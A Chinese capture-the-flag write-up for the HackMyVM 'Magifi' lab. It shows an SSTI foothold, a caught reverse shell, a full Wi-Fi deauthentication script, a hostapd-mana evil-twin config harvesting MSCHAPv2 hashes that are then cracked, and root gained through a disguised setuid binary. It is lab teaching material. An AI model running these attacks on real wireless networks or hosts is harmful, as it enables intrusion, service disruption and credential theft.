---
date: 2025-02-12T17:09:14+08:00
title : 'HackMyVM-Magifi'
categories:
  - Target Machine
tags:
  - hackmyvm
---

为学习相关知识本 writeup 采用正规解法

```text
$ nmap -sVC -O 192.168.31.220 -p 22,80 -o nmapscan/nmap_tcp
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 0c:c6:d6:24:1e:5b:9e:66:25:0a:ba:0a:08:0b:18:40 (RSA)
|   256 9c:c3:1d:ea:22:04:93:b7:81:dd:f2:96:5d:f0:1f:9b (ECDSA)
|_  256 55:41:15:90:ff:1d:53:88:e7:65:91:4f:fd:cf:49:85 (ED25519)
80/tcp open  http    Werkzeug httpd 3.0.4 (Python 3.8.10)
|_http-title: Did not follow redirect to http://hogwarts.htb
|_http-server-header: Werkzeug/3.0.4 Python/3.8.10
MAC Address: 08:00:27:C6:C9:55 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

我们把这个拿下来

是一个 word 文件，我们尝试修改一下

提交之后发现用我们的 pdf 信息生成了这个页面

我们考虑 SSTI

提交之后开始加载

```text
$ nc -lnvp 1234
listening on [any] 1234 ...
connect to [192.168.31.187] from (UNKNOWN) [192.168.31.220] 43948
bash: cannot set terminal process group (959): Inappropriate ioctl for device
bash: no job control in this shell
harry_potter@MagiFi:~/Hogwarts_web$ id
uid=1006(harry_potter) gid=1006(harry_potter) groups=1006(harry_potter)
```

成功弹回 shell

```text
harry_potter@MagiFi:~$ cat user.txt
hogwarts{ea4bc74f09fb69771165e57b1b215de9}

harry_potter@MagiFi:~$ sudo -l
Matching Defaults entries for harry_potter on MagiFi:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User harry_potter may run the following commands on MagiFi:
    (root) NOPASSWD: /usr/sbin/aireplay-ng, /usr/sbin/airmon-ng, /usr/sbin/airodump-ng, /usr/bin/airdecap-ng,
        /usr/bin/hostapd-mana

harry_potter@MagiFi:~$ ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host
       valid_lft forever preferred_lft forever
2: enp0s3: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
    link/ether 08:00:27:c6:c9:55 brd ff:ff:ff:ff:ff:ff
    inet 192.168.31.220/24 brd 192.168.31.255 scope global dynamic enp0s3
       valid_lft 38350sec preferred_lft 38350sec
    inet6 fe80::a00:27ff:fec6:c955/64 scope link
       valid_lft forever preferred_lft forever
14: docker0: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc noqueue state DOWN group default
    link/ether 02:42:2a:2e:da:48 brd ff:ff:ff:ff:ff:ff
    inet 172.17.0.1/16 brd 172.17.255.255 scope global docker0
       valid_lft forever preferred_lft forever
15: wlan0: <BROADCAST,MULTICAST> mtu 1500 qdisc noop state DOWN group default qlen 1000
    link/ether 02:00:00:00:00:00 brd ff:ff:ff:ff:ff:ff
16: wlan1: <BROADCAST,MULTICAST> mtu 1500 qdisc noop state DOWN group default qlen 1000
    link/ether 02:00:00:00:01:00 brd ff:ff:ff:ff:ff:ff
17: wlan2: <BROADCAST,MULTICAST> mtu 1500 qdisc noop state DOWN group default qlen 1000
    link/ether 02:00:00:00:02:00 brd ff:ff:ff:ff:ff:ff
18: wlan3: <BROADCAST,MULTICAST> mtu 1500 qdisc noop state DOWN group default qlen 1000
    link/ether 02:00:00:00:03:00 brd ff:ff:ff:ff:ff:ff
19: wlan4: <BROADCAST,MULTICAST> mtu 1500 qdisc noop state DOWN group default qlen 1000
    link/ether 02:00:00:00:04:00 brd ff:ff:ff:ff:ff:ff
20: wlan5: <BROADCAST,MULTICAST> mtu 1500 qdisc noop state DOWN group default qlen 1000
    link/ether 02:00:00:00:05:00 brd ff:ff:ff:ff:ff:ff
21: wlan6: <BROADCAST,MULTICAST> mtu 1500 qdisc noop state DOWN group default qlen 1000
    link/ether 02:00:00:00:06:00 brd ff:ff:ff:ff:ff:ff
75: wlan60: <BROADCAST,MULTICAST> mtu 1500 qdisc noop state DOWN group default qlen 1000
    link/ether 02:00:00:00:3c:00 brd ff:ff:ff:ff:ff:ff
76: hwsim0: <BROADCAST,MULTICAST> mtu 1500 qdisc noop state DOWN group default qlen 1000
    link/ieee802.11/radiotap 12:00:00:00:00:00 brd ff:ff:ff:ff:ff:ff
78: veth1@if77: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default qlen 1000
    link/ether ee:93:0d:30:d0:3f brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 10.200.1.1/24 scope global veth1
       valid_lft forever preferred_lft forever
    inet6 fe80::ec93:dff:fe30:d03f/64 scope link
       valid_lft forever preferred_lft forever
80: veth2@if79: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default qlen 1000
    link/ether 2a:17:4e:00:ee:63 brd ff:ff:ff:ff:ff:ff link-netnsid 1
    inet 10.200.2.1/24 scope global veth2
       valid_lft forever preferred_lft forever
    inet6 fe80::2817:4eff:fe00:ee63/64 scope link
       valid_lft forever preferred_lft forever
```

知道这一点后，我们决定使用 aircrack-ng 套件扫描可用的无线网络。第一个必要的步骤包括停止任何可能干扰这些工具运行的潜在进程。

```text
harry_potter@MagiFi:~$ sudo airmon-ng check kill

Killing these processes:

    PID Name
    647 dhclient
```

接下来，将其中一个可用的无线设备设置为监听模式。此模式允许设备捕获附近的所有无线流量，而不仅仅是为其准备的流量。

```text
harry_potter@MagiFi:~$ sudo airmon-ng start wlan0

PHY     Interface       Driver          Chipset

phy10   wlan0           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211

                (mac80211 monitor mode vif enabled for [phy10]wlan0 on [phy10]wlan0mon)
                (mac80211 station mode vif disabled for [phy10]wlan0)
phy11   wlan1           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy12   wlan2           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy13   wlan3           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy14   wlan4           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy15   wlan5           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy16   wlan6           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy70   wlan60          mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211

harry_potter@MagiFi:~$ sudo airodump-ng wlan0mon --band abg
harry_potter@MagiFi:~$ sudo airodump-ng wlan0mon --band abg -c 36,40,44 -w /tmp/scans

harry_potter@MagiFi:~$ sudo aireplay-ng -0 1 -a F0:9F:C2:71:22:15 wlan0mon

harry_potter@MagiFi:~$ sudo aireplay-ng -0 1 -a F0:9F:C2:71:22:16 wlan0mon
05:07:56  Waiting for beacon frame (BSSID: F0:9F:C2:71:22:16) on channel 36
NB: this attack is more effective when targeting
a connected wireless client (-c <client's mac>).
05:07:56  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]
```

一直到右上角出现 handshank,就证明我们已经抓到了

```text
harry_potter@MagiFi:/tmp$ sudo aireplay-ng wlan0mon -0 10 -a F0:9F:C2:71:22:16
05:16:29  Waiting for beacon frame (BSSID: F0:9F:C2:71:22:16) on channel 36
NB: this attack is more effective when targeting
a connected wireless client (-c <client's mac>).
05:16:29  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]
05:16:30  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]
05:16:31  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]
05:16:31  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]
05:16:32  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]
05:16:32  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]
05:16:33  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]
05:16:33  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]
05:16:34  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]
05:16:35  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]

harry_potter@MagiFi:/tmp/scans$ ls -la
total 672
drwxrwxr-x  2 harry_potter harry_potter   4096 Feb 26 05:15 .
drwxrwxrwt 13 root         root           4096 Feb 26 05:14 ..
-rw-r--r--  1 root         root         163458 Feb 26 05:16 scan-01.cap
-rw-r--r--  1 root         root           1118 Feb 26 05:16 scan-01.csv
-rw-r--r--  1 root         root           1124 Feb 26 05:16 scan-01.kismet.csv
-rw-r--r--  1 root         root           9912 Feb 26 05:16 scan-01.kismet.netxml
-rw-r--r--  1 root         root         492402 Feb 26 05:16 scan-01.log.csv

harry_potter@MagiFi:/tmp/scans$ scp scan-01.cap dingtom@192.168.31.187:/home/dingtom



commonName=Hogwarts Certificate Authority
countryName=ES
emailAddress=ca@hogwarts.htb
emailAddress=server@hogwarts.htb
localityName=Madrid
organizationName=Hogwarts
stateOrProvinceName=Madrid

harry_potter@hogwarts:/tmp$ cp -R /etc/freeradius/3.0/certs certs
harry_potter@hogwarts:/tmp$ chmod -R 777 certs/
harry_potter@hogwarts:/tmp$ vim certs/ca.cnf
harry_potter@hogwarts:/tmp$ vim certs/server.cnf

harry_potter@hogwarts:/tmp$ grep '\\[certificate_authority\\]' -A 7 certs/ca.cnf
[certificate_authority]
countryName             = ES
stateOrProvinceName     = Madrid
localityName            = Madrid
organizationName        = Hogwarts
emailAddress            = ca@hogwarts.htb
commonName              = "Hogwarts Certificate Authority"

harry_potter@hogwarts:/tmp$ grep '\\[server\\]' -A 7 certs/server.cnf
[server]
countryName             = ES
stateOrProvinceName     = Madrid
localityName            = Madrid
organizationName        = Hogwarts
emailAddress            = server@hogwarts.htb
commonName              = "Hogwarts Certificate Authority"

harry_potter@hogwarts:/tmp/certs$ make

harry_potter@hogwarts:/tmp$ cat mana.eap_user
*     PEAP,TTLS,TLS,FAST
"t"   TTLS-PAP,TTLS-CHAP,TTLS-MSCHAP,MSCHAPV2,MD5,GTC,TTLS,TTLS-MSCH APV2   "pass"   [2]

harry_potter@hogwarts:/tmp/attacks$ cat mana.conf
ssid=wifi-college
interface=wlan1
driver=nl80211
channel=1
hw_mode=g
ieee8021x=1
eap_server=1
eapol_key_index_workaround=0
eap_user_file=/tmp/mana.eap_user
ca_cert=/tmp/certs/ca.pem
server_cert=/tmp/certs/server.pem
private_key=/tmp/certs/server.key
private_key_passwd=whatever
dh_file=/tmp/attacks/certs/dh
auth_algs=1
wpa=2
wpa_key_mgmt=WPA-EAP
wpa_pairwise=CCMP TKIP
mana_wpe=1
mana_credout=/tmp/hostapd.credout
mana_eapsuccess=1
mana_eaptls=1

harry_potter@hogwarts:/tmp$ sudo hostapd-mana mana.conf

harry_potter@hogwarts:/tmp$ cat deauth.sh
#!/bin/bash

wlan1="wlan3"
wlan2="wlan4"
wlan3="wlan5"

bssid1Channel="44"
bssid2Channel="36"
bssid3Channel="40"

bssid1="F0:9F:C2:71:22:15"
bssid2="F0:9F:C2:71:22:16"
bssid3="F0:9F:C2:71:22:17"

check_monitor_mode() {
  interface=$1
  channel=$2
  mode=$(iwconfig ${interface}mon 2>/dev/null | grep "Mode:Monitor")
  if [ -z "$mode" ]; then
    sudo airmon-ng start $interface $channel
  fi
}

run_aireplay() {
  interface=$1
  bssid=$2
  sudo aireplay-ng -0 30 -a $bssid ${interface}mon
}

check_monitor_mode $wlan1 $bssid1Channel
check_monitor_mode $wlan2 $bssid2Channel
check_monitor_mode $wlan3 $bssid3Channel

echo "Running deauthentication attack..."

run_aireplay $wlan1 $bssid1 &
run_aireplay $wlan2 $bssid2 &
run_aireplay $wlan3 $bssid3 &

wait

harry_potter@hogwarts:/tmp/attacks$ chmod +x deauth.sh
harry_potter@hogwarts:/tmp/attacks$ ./deauth.sh

PHY     Interface       Driver          Chipset

phy10   wlan0mon        mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy11   wlan1           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy12   wlan2           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy13   wlan3           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211

                (mac80211 monitor mode vif enabled for [phy13]wlan3 on [phy13]wlan3mon)
                (mac80211 station mode vif disabled for [phy13]wlan3)
phy14   wlan4           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy15   wlan5           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy16   wlan6           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy70   wlan60          mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211

PHY     Interface       Driver          Chipset

phy10   wlan0mon        mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy11   wlan1           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy12   wlan2           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy13   wlan3mon        mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy14   wlan4           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211

                (mac80211 monitor mode vif enabled for [phy14]wlan4 on [phy14]wlan4mon)
                (mac80211 station mode vif disabled for [phy14]wlan4)
phy15   wlan5           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy16   wlan6           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy70   wlan60          mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211

PHY     Interface       Driver          Chipset

phy10   wlan0mon        mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy11   wlan1           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy12   wlan2           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy13   wlan3mon        mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy14   wlan4mon        mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy15   wlan5           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211

                (mac80211 monitor mode vif enabled for [phy15]wlan5 on [phy15]wlan5mon)
                (mac80211 station mode vif disabled for [phy15]wlan5)
phy16   wlan6           mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211
phy70   wlan60          mac80211_hwsim  Software simulator of 802.11 radio(s) for mac80211

Running deauthentication attack...
09:42:37  Waiting for beacon frame (BSSID: F0:9F:C2:71:22:17) on channel 40
09:42:37  Waiting for beacon frame (BSSID: F0:9F:C2:71:22:16) on channel 36
09:42:37  Waiting for beacon frame (BSSID: F0:9F:C2:71:22:15) on channel 44
NB: this attack is more effective when targeting
a connected wireless client (-c <client's mac>).
NB: this attack is more effective when targeting
a connected wireless client (-c <client's mac>).
NB: this attack is more effective when targeting
a connected wireless client (-c <client's mac>).
09:42:37  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:17]
09:42:37  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]
09:42:37  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:15]
09:42:37  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:17]
09:42:37  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:16]
09:42:37  Sending DeAuth (code 7) to broadcast -- BSSID: [F0:9F:C2:71:22:15]
...
wlan1: STA 64:32:a8:07:6c:42 IEEE 802.11: authenticated
wlan1: STA 64:32:a8:07:6c:43 IEEE 802.11: authenticated
wlan1: STA 64:32:a8:07:6c:43 IEEE 802.11: associated (aid 1)
wlan1: CTRL-EVENT-EAP-STARTED 64:32:a8:07:6c:43
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=1
wlan1: STA 64:32:a8:07:6c:42 IEEE 802.11: associated (aid 2)
MANA EAP Identity Phase 0: Hogwarts\\tom.riddle
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=25
wlan1: CTRL-EVENT-EAP-STARTED 64:32:a8:07:6c:42
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=1
MANA EAP Identity Phase 0: Hogwarts\\minerva.mcgonagall
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=25
MANA EAP Identity Phase 1: Hogwarts\\tom.riddle
MANA EAP EAP-MSCHAPV2 ASLEAP user=tom.riddle | asleap -C 37:22:84:8f:c6:d2:61:47 -R 3a:ad:e5:f1:f9:b9:bc:a8:e1:1c:08:6e:a5:0a:31:ba:f2:b9:b5:2b:df:4c:ad:a3
MANA EAP EAP-MSCHAPV2 JTR | tom.riddle:$NETNTLM$3722848fc6d26147$3aade5f1f9b9bca8e11c086ea50a31baf2b9b52bdf4cada3:::::::
MANA EAP EAP-MSCHAPV2 HASHCAT | tom.riddle::::3aade5f1f9b9bca8e11c086ea50a31baf2b9b52bdf4cada3:3722848fc6d26147
EAP-MSCHAPV2: Derived Master Key - hexdump(len=16): b6 bb ce e8 9a 7b 2d b7 52 95 79 07 3a e8 08 c8
MANA EAP Identity Phase 1: Hogwarts\\minerva.mcgonagall
MANA EAP EAP-MSCHAPV2 ASLEAP user=minerva.mcgonagall | asleap -C 89:9f:50:5d:b5:bd:e8:c9 -R d8:f1:af:48:ff:21:9e:6d:c1:21:a5:a3:ea:cc:ef:a9:84:94:47:2f:96:2e:6f:9e
MANA EAP EAP-MSCHAPV2 JTR | minerva.mcgonagall:$NETNTLM$899f505db5bde8c9$d8f1af48ff219e6dc121a5a3eaccefa98494472f962e6f9e:::::::
MANA EAP EAP-MSCHAPV2 HASHCAT | minerva.mcgonagall::::d8f1af48ff219e6dc121a5a3eaccefa98494472f962e6f9e:899f505db5bde8c9
EAP-MSCHAPV2: Derived Master Key - hexdump(len=16): 6d 3b 63 23 43 aa c4 9e f8 67 5e 19 23 df 33 f5
wlan1: STA 64:32:a8:07:6c:41 IEEE 802.11: authenticated
wlan1: STA 64:32:a8:07:6c:41 IEEE 802.11: associated (aid 3)
wlan1: CTRL-EVENT-EAP-STARTED 64:32:a8:07:6c:41
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=1
MANA EAP Identity Phase 0: Hogwarts\\albus.dumbledore
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=25
MANA EAP Identity Phase 1: Hogwarts\\albus.dumbledore
MANA EAP EAP-MSCHAPV2 ASLEAP user=albus.dumbledore | asleap -C 3c:fd:a9:12:c0:17:c5:65 -R ae:7f:62:61:c9:dd:d6:ee:e0:e7:ad:37:cb:a6:da:8d:29:04:05:e2:2b:3f:13:33
MANA EAP EAP-MSCHAPV2 JTR | albus.dumbledore:$NETNTLM$3cfda912c017c565$ae7f6261c9ddd6eee0e7ad37cba6da8d290405e22b3f1333:::::::
MANA EAP EAP-MSCHAPV2 HASHCAT | albus.dumbledore::::ae7f6261c9ddd6eee0e7ad37cba6da8d290405e22b3f1333:3cfda912c017c565
EAP-MSCHAPV2: Derived Master Key - hexdump(len=16): e7 53 08 61 bc ef d0 e8 dd 23 3c 8a d6 15 61 d6
wlan1: STA 64:32:a8:07:6c:40 IEEE 802.11: authenticated
wlan1: STA 64:32:a8:07:6c:40 IEEE 802.11: associated (aid 1)
wlan1: CTRL-EVENT-EAP-STARTED 64:32:a8:07:6c:40
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=1
MANA EAP Identity Phase 0: Hogwarts\\rubeus.hagrid
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=25
MANA EAP Identity Phase 1: Hogwarts\\rubeus.hagrid
MANA EAP EAP-MSCHAPV2 ASLEAP user=rubeus.hagrid | asleap -C 5c:ec:dd:99:cc:46:73:18 -R 00:52:6b:2a:03:02:f6:45:e8:0b:2d:56:49:d2:0d:c8:c7:8b:31:2b:6c:5f:d8:c2
MANA EAP EAP-MSCHAPV2 JTR | rubeus.hagrid:$NETNTLM$5cecdd99cc467318$00526b2a0302f645e80b2d5649d20dc8c78b312b6c5fd8c2:::::::
MANA EAP EAP-MSCHAPV2 HASHCAT | rubeus.hagrid::::00526b2a0302f645e80b2d5649d20dc8c78b312b6c5fd8c2:5cecdd99cc467318
EAP-MSCHAPV2: Derived Master Key - hexdump(len=16): 00 e6 22 41 06 1a 26 cf 02 b5 ab 33 dd c1 7e 0f

$ john --wordlist=/usr/share/wordlists/rockyou.txt hash
blackhogwarts    (tom.riddle)

tom.riddle@hogwarts:~$ file .horcrux.png
.horcrux.png: setuid data
tom.riddle@hogwarts:~$ xxd -l 8 .horcrux.png
00000000: 8950 4e47 0201 0100                      .PNG....
tom.riddle@hogwarts:~$ cp .horcrux.png tmp.png
tom.riddle@hogwarts:~$ xxd tmp.png | sed 's/8950 4e47/7f45 4c46/' | xxd_horcrux -r -O .horcrux.png
tom.riddle@hogwarts:~$ ./.horcrux.png
root@hogwarts:~# id
uid=0(root) gid=0(root) groups=0(root),1004(tom.riddle)

root@MagiFi:/root# cat root.tXt
hogwarts{5ed0818c0181fe97f744d7b1b51dd9c7]
```

原页链接（显示文字与地址不同）

```text
file://[certificate_authority/%5d
file://[server/%5d
```
